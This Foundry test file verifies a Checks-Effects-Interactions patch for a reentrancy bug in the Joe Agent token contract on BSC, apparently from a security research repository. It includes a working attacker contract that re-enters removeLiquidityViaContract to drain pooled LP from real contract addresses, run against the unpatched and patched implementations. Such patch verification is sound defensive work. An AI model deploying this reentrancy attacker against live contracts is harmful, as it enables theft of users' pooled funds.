// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Joe Agent (JOE, BSC, May 2026) removeLiquidityViaContract reentrancy.
//
// The fix (patch/fix.diff): _removeLiquidityViaContract() writes lpInfo[user].lpAmount and
// lpPrincipalValue[user] BEFORE the router burn and the BNB call, instead of after them
// (Checks-Effects-Interactions). The patched runtime in
// patch/runtime/0xb12ce0a21f67a9fc3c8ad1c7dbc4b017b7e67319.hex is the patched source
// (patch/src/contracts/JoeAgentToken.sol) compiled with the on-chain implementation's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs. It is etched over the implementation behind the JOE proxy.
//
// Run: _shared/run_poc.sh 2026-05-JoeAgent_exp --match-path test/JoeAgent_patch.sol -vv

interface IJoeAgentP {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function zapNativeForLP(address parent, uint256 amountOutMin, uint256 amountTokenMin, uint256 amountETHMin, uint256 deadline)
        external
        payable;
    function removeLiquidityViaContract(uint256 liquidity, uint256 amountTokenMin, uint256 amountETHMin, uint256 deadline)
        external;
    function lpInfo(address user) external view returns (uint256 lpAmount, uint256 lastAddLpTime);
    function lpPrincipalValue(address user) external view returns (uint256);
}

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
}

IJoeAgentP constant JOE = IJoeAgentP(0xef0f12d08d66e76E1866e60F30a0DaA578e00c04);
address constant JOE_IMPL = 0xB12Ce0a21f67a9fc3c8AD1C7DBC4B017B7E67319;
address constant PAIR = 0x7e5396A6b56372D1Ee42ab6b199bc2d5A8540f9c;
address constant REFERRER = 0x324344f20CEb0b58E0D35a06fb1B3892ac1A8d9D;

/// The attack from test/JoeAgent_exp.sol (JoeAgentAttacker), unchanged apart from its name.
contract JoeAgentPatchAttacker {
    IJoeAgentP public immutable joe;
    address public immutable referrer;

    uint256 public lpAmount;
    uint256 public targetLoops;
    uint256 public drainCalls;

    constructor(IJoeAgentP _joe, address _referrer) {
        joe = _joe;
        referrer = _referrer;
    }

    function seedPosition() external payable {
        joe.zapNativeForLP{value: msg.value}(referrer, 0, 0, 0, block.timestamp + 1000);
        (lpAmount,) = joe.lpInfo(address(this));
    }

    function drain(uint256 _targetLoops) external {
        targetLoops = _targetLoops;
        drainCalls = 0;
        _withdraw();
        uint256 joeBal = joe.balanceOf(address(this));
        if (joeBal > 0) joe.transfer(msg.sender, joeBal);
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    function _withdraw() internal {
        drainCalls++;
        joe.removeLiquidityViaContract(lpAmount, 0, 0, block.timestamp + 1000);
    }

    receive() external payable {
        if (drainCalls < targetLoops) {
            _withdraw();
        }
    }
}

contract JoeAgentPatchTest is Test {
    address constant ATTACKER = 0xAA761779945dCC5f26064fC6dCb36FFaB6AC7610;
    uint256 constant ATTACK_BLOCK = 100_812_531;
    uint256 constant SEED_BNB = 5 ether;
    uint256 constant LOOPS = 25;
    string constant PATCHED_RUNTIME = "patch/runtime/0xb12ce0a21f67a9fc3c8ad1c7dbc4b017b7e67319.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", ATTACK_BLOCK - 1);
        vm.label(address(JOE), "JoeAgent");
        vm.label(JOE_IMPL, "JoeAgentImpl");
        vm.label(PAIR, "JOE_WBNB_Pair");
    }

    function _applyPatch() internal {
        vm.etch(JOE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _seed() internal returns (JoeAgentPatchAttacker attacker) {
        // CREATE2: the fork state already has code at this test contract's first CREATE address
        // (the original test/JoeAgent_exp.sol fails with CreateCollision for that reason).
        attacker = new JoeAgentPatchAttacker{salt: keccak256("JoeAgentPatch")}(JOE, REFERRER);
        vm.deal(ATTACKER, SEED_BNB);
        vm.prank(ATTACKER);
        attacker.seedPosition{value: SEED_BNB}();
        vm.warp(block.timestamp + 1 hours);
        vm.roll(block.number + 1);
    }

    /// Control: the unpatched implementation pays one position out 25 times.
    function test_vulnerable_reentrancyDrainsPooledLp() public {
        JoeAgentPatchAttacker attacker = _seed();
        uint256 custodyBefore = IERC20P(PAIR).balanceOf(address(JOE));

        vm.prank(ATTACKER);
        attacker.drain(LOOPS);

        uint256 custodyAfter = IERC20P(PAIR).balanceOf(address(JOE));
        emit log_named_decimal_uint("vulnerable: attacker EOA BNB", ATTACKER.balance, 18);
        emit log_named_decimal_uint("vulnerable: custodied LP burned", custodyBefore - custodyAfter, 18);
        assertEq(attacker.drainCalls(), LOOPS, "re-entered LOOPS times");
        assertGt(ATTACKER.balance, 10 * SEED_BNB, "vulnerable JOE pays out far more than the 5 BNB position");
        assertEq(custodyBefore - custodyAfter, LOOPS * attacker.lpAmount(), "one position burned 25 times");
    }

    /// The patched implementation: the same attack reverts and the pooled LP stays in custody.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        JoeAgentPatchAttacker attacker = _seed();
        uint256 position = attacker.lpAmount();
        uint256 custodyBefore = IERC20P(PAIR).balanceOf(address(JOE));
        uint256 jbnbBefore = address(JOE).balance;
        emit log_named_decimal_uint("patched: attacker position (LP)", position, 18);
        emit log_named_decimal_uint("patched: custodied LP before", custodyBefore, 18);

        vm.prank(ATTACKER);
        vm.expectRevert(bytes("eth transfer failed"));
        attacker.drain(LOOPS);

        (uint256 lpAfter,) = JOE.lpInfo(address(attacker));
        emit log_named_decimal_uint("patched: custodied LP after", IERC20P(PAIR).balanceOf(address(JOE)), 18);
        emit log_named_decimal_uint("patched: attacker EOA BNB", ATTACKER.balance, 18);
        assertEq(IERC20P(PAIR).balanceOf(address(JOE)), custodyBefore, "no custodied LP burned");
        assertEq(address(JOE).balance, jbnbBefore, "JOE BNB unchanged");
        assertEq(ATTACKER.balance, 0, "attacker received no BNB");
        assertEq(JOE.balanceOf(ATTACKER), 0, "attacker received no JOE");
        assertEq(lpAfter, position, "attacker keeps only its own credit");
    }

    /// The patch keeps withdrawals working: an honest depositor withdraws in two steps, each
    /// paying out once and reducing the credit by exactly what was withdrawn.
    function test_patched_honestWithdrawStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 2 ether);
        vm.prank(alice);
        JOE.zapNativeForLP{value: 2 ether}(REFERRER, 0, 0, 0, block.timestamp + 1000);
        (uint256 lp,) = JOE.lpInfo(alice);
        uint256 principal = JOE.lpPrincipalValue(alice);
        assertGt(lp, 0, "credited");
        vm.warp(block.timestamp + 1 hours);
        vm.roll(block.number + 1);

        uint256 custodyBefore = IERC20P(PAIR).balanceOf(address(JOE));
        uint256 half = lp / 2;
        vm.prank(alice);
        JOE.removeLiquidityViaContract(half, 0, 0, block.timestamp + 1000);
        (uint256 lpMid,) = JOE.lpInfo(alice);
        assertEq(lpMid, lp - half, "credit reduced by the withdrawn LP");
        assertEq(IERC20P(PAIR).balanceOf(address(JOE)), custodyBefore - half, "exactly that LP burned");
        assertGt(alice.balance, 0, "BNB paid out");
        assertGt(JOE.balanceOf(alice), 0, "JOE paid out");
        assertApproxEqAbs(JOE.lpPrincipalValue(alice), principal - (principal * half) / lp, 1, "principal reduced pro rata");

        vm.prank(alice);
        JOE.removeLiquidityViaContract(lp - half, 0, 0, block.timestamp + 1000);
        (uint256 lpEnd,) = JOE.lpInfo(alice);
        assertEq(lpEnd, 0, "fully withdrawn");
        assertEq(JOE.lpPrincipalValue(alice), 0, "principal cleared");
        assertEq(IERC20P(PAIR).balanceOf(address(JOE)), custodyBefore - lp, "only alice's LP left custody");
        emit log_named_decimal_uint("patched: alice BNB back from a 2 BNB zap", alice.balance, 18);

        vm.prank(alice);
        vm.expectRevert(bytes("insufficient lp units"));
        JOE.removeLiquidityViaContract(1, 0, 0, block.timestamp + 1000);
    }
}
